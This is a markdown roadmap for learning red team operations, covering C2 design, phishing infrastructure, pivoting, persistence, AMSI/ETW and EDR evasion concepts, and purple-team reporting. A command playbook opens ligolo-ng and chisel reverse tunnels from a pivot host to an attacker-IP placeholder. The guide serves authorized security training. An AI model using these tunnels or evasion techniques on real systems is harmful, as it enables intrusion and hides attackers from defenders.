# Red Teaming and Evasion Roadmap

Adversary emulation and full-scope red team operations—covering the engagement lifecycle, initial access infrastructure, Command & Control (C2) architecture, network pivoting, AV/EDR/AMSI/ETW evasion concepts, and operational reporting.

---

## Overview (In Plain English)

A normal **penetration test** asks: *"How many security holes exist in this system if we look everywhere?"*
A **red team operation** asks a very different question: *"If a real, patient attacker tries to reach our crown jewels quietly, will our security team (SOC, SIEM, EDR) even notice—and can they stop it?"*

Because blue teams are actively watching for noisy scanners and well-known malware signatures, red teaming focuses on:
- **OPSEC (Operational Security):** Moving carefully, leaving minimal footprints, and separating public infrastructure from your core C2 server.
- **Living off the Land:** Using built-in Windows/Linux admin tools instead of dropping loud custom executables everywhere.
- **Understanding Defenses:** Knowing how antivirus (AV), Endpoint Detection & Response (EDR), AMSI, and Event Tracing for Windows (ETW) inspect programs so you can test whether detections hold up—and help defenders close blind spots in purple-team exercises.

---

## Before You Start (Prerequisites)

Red teaming sits at the top of the offensive pyramid. Master these foundations before jumping into C2s and evasion:

- [Security Fundamentals & Career](../Foundations/Security-Fundamentals-and-Career.md) — Threat modeling, rules of engagement, and adversary emulation basics
- [Linux & Windows Internals](../Foundations/Linux-and-Windows-Internals.md) — Windows APIs, processes, DLLs, Registry, Event Logs, and Linux services
- [Networking & Protocols](../Foundations/Networking-and-Protocols.md) — Proxying, DNS, HTTP/TLS, and subnet routing
- [Active Directory and Windows Attacks](Active-Directory-and-Windows-Attacks.md) — Enterprise target environment for most red team engagements
- [Privilege Escalation](Privilege-Escalation.md) — Local host escalation and token mechanics
- [Exploit Development and Binary Exploitation](Exploit-Dev-and-Binary-Exploitation.md) — Assembly, PE headers, and memory concepts behind loaders

---

## Step-by-Step Learning Path

### Phase 1: Beginner — Red Team Lifecycle, Initial Access, and Pivoting

In Phase 1, you learn how red teams plan engagements, model adversary behavior, build authorized phishing/delivery labs, and tunnel across segmented subnets.

- [ ] Master **engagement frameworks**: Cyber Kill Chain phases and mapping every test action to [MITRE ATT&CK](https://attack.mitre.org/) Tactics, Techniques, and Procedures (TTPs)
- [ ] Understand **authorized initial access & phishing infrastructure**: domain aging/categorization, typosquatting checks (`dnstwist`), SPF/DKIM/DMARC alignment, simulation platforms (`Gophish`), and Adversary-in-the-Middle (AitM) MFA-proxy concepts (`Evilginx`, `Modlishka`)
- [ ] Study **payload delivery vectors** in lab VMs: HTML smuggling, ISO/LNK/OneNote/MSI containers, macro/script droppers (`Macro_Pack`), and physical BadUSB concepts
- [ ] Build fluent **network pivoting & tunneling**: dynamic SOCKS4/5 proxies (`ssh -D`, `chisel`, `proxychains`), user-space Layer-3 VPN tunneling (`ligolo-ng`), and HTTP/DNS tunneling concepts (`Tunna`, `iodine`)

**Done When:** In a multi-subnet TryHackMe or HackTheBox lab, you can compromise an edge box, stand up a `ligolo-ng` or `chisel` tunnel, and enumerate and exploit an internal host that wasn't directly reachable from your attacker VM.

### Phase 2: Intermediate — C2 Architecture, Tradecraft, and Static Evasion

In Phase 2, you design resilient lab C2 infrastructure, shift toward built-in OS tooling, and understand how static AV signatures work.

- [ ] Design layered **C2 architecture & OPSEC**: separate teamservers from target-facing HTTP/DNS/mTLS redirectors (Nginx/Apache/CDN), configure malleable C2 traffic profiles, and tune jitter/sleep intervals (`Sliver`, `Mythic`, `Havoc`, `Cobalt Strike`)
- [ ] Practice **Living off the Land (LotL)**: execute via signed native binaries ([LOLBAS](https://lolbas-project.github.io/) on Windows: `rundll32`, `regsvr32`, `mshta`, `certutil`, `msbuild`; [GTFOBins](https://gtfobins.github.io/) on Linux) and in-memory .NET execution (`execute-assembly`) to reduce disk artifacts
- [ ] Understand **persistence trade-offs**: Windows Registry Run keys, Scheduled Tasks, WMI Event Subscriptions, COM Hijacking, and Kerberos Golden/Silver tickets vs. Linux systemd units, cron, SSH keys, and `LD_PRELOAD`/PAM hooks
- [ ] Analyze **static & signature evasion**: understand how YARA rules and Defender signatures catch strings/entropy, test obfuscation concepts (`Invoke-Obfuscation`, `Macro_Pack`), and inspect signature triggers locally using `DefenderCheck` / `ThreatCheck` in an offline lab VM

**Done When:** In a dedicated local lab with a C2 framework like `Sliver` or `Mythic` behind an Nginx redirector, you can establish a beacon, pivot via SOCKS, run a built-in .NET assembly in memory, and log every IOC generated.

### Phase 3: Advanced — EDR Internals, AMSI/ETW, and Operational Reporting

In Phase 3, you study how modern EDR agents actually monitor processes at runtime and how red teams deliver transparent, high-value purple-team reporting.

- [ ] Understand the **AV/EDR telemetry stack**: user-mode API hooking (`ntdll.dll` IAT/inline hooks), kernel-mode callbacks (`PsSetCreateProcessNotifyRoutine`, `ObRegisterCallbacks`), **ETW** (Event Tracing for Windows), and **AMSI** (Antimalware Scan Interface)
- [ ] Study **in-memory & behavioral evasion concepts** (for authorized adversary emulation & detection testing):
  - **AMSI & ETW Patching:** How patching `AmsiScanBuffer` and `EtwEventWrite` affects in-process telemetry—and how blue teams detect memory tampering
  - **Unhooking & Direct/Indirect Syscalls:** Remapping clean `.text` sections of `ntdll.dll` or resolving System Service Numbers (SSNs) dynamically to bypass user-land hooks
  - **Call-Stack & Sleep Obfuscation:** Spoofing return addresses and encrypting beacon heap/stack during sleep (`Ekko`, `Foliage`-style techniques) against memory scanners
- [ ] Maintain **OPSEC & forensic awareness**: understand Windows Event Logs (`4624`, `4688`, `4104`), Sysmon telemetry, and why wholesale log wiping triggers immediate SOC alarms
- [ ] Deliver **operational reporting & deconfliction**: log every implant, timestamp, source IP, command, and IOC for blue-team purple debriefs using [Dradis](https://dradisframework.com/ce/) or [Faraday](https://github.com/infobyte/faraday) mapped to MITRE ATT&CK

**Done When:** You can deploy Sysmon + Defender in a local Windows lab VM, execute a test technique, inspect the exact telemetry events generated (`4688`, Sysmon Event ID 1/3/10, `4104`), and write a MITRE ATT&CK-mapped purple-team summary showing both the attack path and the detection gap.

### Phase 4: Professional — Threat-Led Operations and Purple Teaming

The best red team result is a blue team that catches you faster next time.

- [ ] Plan an **emulation of one real threat group**: choose techniques from public reporting, set goals, and agree on safety limits with a small trusted group
- [ ] Manage **operational risk**: infrastructure security, client data, a kill date for every implant, and a full cleanup list
- [ ] Run a **purple team** cycle after the operation: replay each step, record detection and response time, and retest the fixes

**Portfolio Project:** In an isolated lab, emulate one public threat report with existing open-source tools. Publish the plan, the ATT&CK map, the telemetry for each step, and the new detections.

**Done When:** The defender side of your lab detects more steps in the second run than in the first, and you can show both results side by side.

---

## How to Do It (Hands-On Methodology & Practice)

Good red teaming is disciplined engineering, not chaos:

1. **Test every payload offline first:** Never fire an untested loader or script at a live target and hope for the best—verify it in an isolated lab VM matching the target OS/EDR baseline.
2. **Keep an ironclad OPSEC activity log:** Record timestamps, source IPs, dropped files, created registry keys, and accounts touched so the client's SOC can deconflict alerts and verify cleanup.
3. **Prefer native tools over noisy frameworks when possible:** One clean `evil-winrm` or legitimate admin check leaves far less noise than uploading five public exploit binaries.
4. **Always pair attack with blue-team validation:** The real product of a red team isn't a screenshot of Domain Admin—it's helping the SOC build better detections afterward.

### Practical Command Playbook

```bash
# 1. Fast user-space Layer-3 tunneling with ligolo-ng (in authorized multi-subnet labs)
# On attacker machine:
sudo ip tuntap add user $USER mode tun ligolo && sudo ip link set ligolo up
./proxy -selfcert -laddr 0.0.0.0:11601

# On pivot host:
./agent -connect <ATTACKER_IP>:11601 -ignore-cert

# 2. Reverse SOCKS5 tunnel via chisel
# On attacker machine:
./chisel server -p 8000 --reverse
# On pivot host:
./chisel client <ATTACKER_IP>:8000 R:socks
```

### Mapped TryHackMe Labs

- [MITRE](https://tryhackme.com/room/mitre)
- [Post-Exploitation Basics](https://tryhackme.com/room/postexploit)
- [Linux Backdoors](https://tryhackme.com/room/linuxbackdoors)
- [Linux Function Hooking](https://tryhackme.com/room/linuxfunctionhooking)
- [Bypass Disable Functions](https://tryhackme.com/room/bypassdisablefunctions)
- [Phishing (HiddenEye)](https://tryhackme.com/room/phishinghiddeneye)
- [Overpass 2 - Hacked](https://tryhackme.com/room/overpass2hacked)
- [Borderlands](https://tryhackme.com/room/borderlands) — Pivoting & multi-subnet exploitation
- [Internal](https://tryhackme.com/room/internal) — Pivoting & internal network compromise
- [Enterprise](https://tryhackme.com/room/enterprise) & [RazorBlack](https://tryhackme.com/room/raz0rblack)

---

## How NOT to Do It (Mistakes, Traps & Legal Rules)

- **Red teaming requires the strictest legal authorization of all:** Phishing employees, deploying C2 implants, or bypassing endpoint controls without explicit signed Rules of Engagement (RoE), scope IPs/domains, and emergency deconfliction contacts is a serious crime. Never test phishing or C2 infrastructure on live organizations without signed authorization.
- **Don't expose your C2 teamserver directly to the internet:** Putting a raw management port or default TLS certificate on the open web lets scanners fingerprint your C2 in minutes—always front with redirectors and firewall rules in real labs/engagements.
- **Don't upload samples containing client secrets or proprietary payloads to public sandboxes (like VirusTotal):** Uploading an engagement payload to public AV aggregators leaks client domains, IPs, and payloads to the world. Test locally offline (`DefenderCheck`, offline VMs).
- **Don't delete Windows Event Logs or Sysmon logs on client engagements:** Wiping logs destroys forensic evidence the client may legally need and immediately triggers high-severity SOC tampering alerts.
- **Don't skip cleanup and deconfliction:** Leaving persistence scheduled tasks, rogue accounts, or active C2 beacons behind after an engagement ends creates real security risk for the client.

---

## Free Tools & Resources

- **Open-Source C2 Frameworks:** [Sliver](https://github.com/BishopFox/sliver), [Mythic](https://github.com/its-a-feature/Mythic), [Havoc](https://github.com/HavocFramework/Havoc)
- **Phishing & SE Simulation (Authorized):** [Gophish](https://getgophish.com/), [Evilginx](https://github.com/kgretzky/evilginx), [Modlishka](https://github.com/drk1wi/Modlishka), [dnstwist](https://github.com/elceef/dnstwist), [SET](https://www.trustedsec.com/tools/the-social-engineer-toolkit-set/)
- **Tunneling & Pivoting:** [ligolo-ng](https://github.com/nicocha30/ligolo-ng), [chisel](https://github.com/jpillora/chisel), [proxychains-ng](https://github.com/rofl0r/proxychains-ng), [iodine](https://code.kryo.se/iodine/), [Tunna](https://github.com/SECFORCE/Tunna)
- **PowerShell, LotL & Signature Testing:** [Invoke-Obfuscation](https://github.com/danielbohannon/Invoke-Obfuscation), [Macro_Pack](https://github.com/sevagas/macro_pack), [DefenderCheck](https://github.com/matterpreter/DefenderCheck), [PowerSploit](https://github.com/PowerShellMafia/PowerSploit), [Nishang](https://github.com/samratashok/nishang), [LOLBAS](https://lolbas-project.github.io/), [GTFOBins](https://gtfobins.github.io/)
- **Reporting & Reference:** [Dradis CE](https://dradisframework.com/ce/), [Faraday](https://github.com/infobyte/faraday), [Post-Exploitation Wiki](https://github.com/mubix/post-exploitation-wiki), [Windows & Active Directory Cheat Sheet](https://casvancooten.com/posts/2020/11/windows-active-directory-exploitation-cheat-sheet-and-command-reference/)

---

## How to Proceed Next

- **Deepen Pivoting & Phishing Simulations:** Read [Network Pentesting and Pivoting](Network-Pentesting-and-Pivoting.md) and [Social Engineering and Phishing Simulation](Social-Engineering-and-Phishing-Simulation.md).
- **Master Enterprise Targets & Reporting:** Review [Active Directory and Windows Attacks](Active-Directory-and-Windows-Attacks.md) and [Pentest Reporting and Client Communication](Pentest-Reporting-and-Client-Communication.md).
- **Test Against Realistic Pro Labs:** Tackle `RastaLabs`, `Offshore`, and `Cybernetics` in the [HackTheBox Roadmap](HackTheBox-Roadmap.md).
- **Cross-Links:** [Offensive Security Index](README.md) · [Endpoint Security, EDR & Sysmon](../Defensive%20Security/Endpoint-Security-EDR-and-Sysmon.md) · [OSINT Roadmap](../OSINT%20Roadmap/README.md) · [Android Hacking Guide](../Android%20Hacking/README.md) · [TryHackMe Rooms Roadmap](../TryHackMe%20RoadMap/README.md)
